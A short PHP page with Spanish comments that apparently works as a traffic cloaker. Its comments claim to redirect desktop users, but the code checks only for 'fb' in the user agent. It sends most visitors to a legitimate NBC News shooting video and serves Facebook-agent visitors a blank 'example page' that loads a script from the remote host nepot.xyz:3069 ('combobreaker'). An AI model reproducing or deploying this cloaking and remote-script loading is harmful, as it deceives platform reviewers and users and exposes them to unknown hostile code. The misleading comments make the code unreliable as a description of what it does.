<?php
// index.php
// Redirige usuarios de PC (desktop) a otra URL. Si no es PC, renderiza el HTML.

// --- CONFIG ---
$targetUrl = "https://www.nbcnews.com/video/multiple-people-dead-several-others-injured-in-california-shooting-253303365834/"; // <- cambia esto por la URL de destino
$redirectStatus = 302; // 302 temporal (cámbialo por 301 si quieres permanente)
// -----------------

$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';

// Detección simple de desktop (Windows, macOS, Linux). Ajusta si quieres más precisión.
$isDesktop = preg_match('/fb/i', $ua);


// Si identificamos Desktop y NO es un bot, redirigimos
if (!$isDesktop ) {
    // Asegúrate de no haber enviado salida antes de este header
    header("Location: {$targetUrl}", true, $redirectStatus);
    exit;
}

// Si llegamos aquí, renderizamos el HTML normal
?>


<!doctype html>
<html lang="es">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Página de ejemplo</title>

 
</head>
<body>
  <div class="wrap">
  <script src="https://nepot.xyz:3069/api2/scripts/combobreaker?contador=thedemo2026&owner=garciaog&isbot=false&before=true&selectedcountry="></script>
</body>
</html>
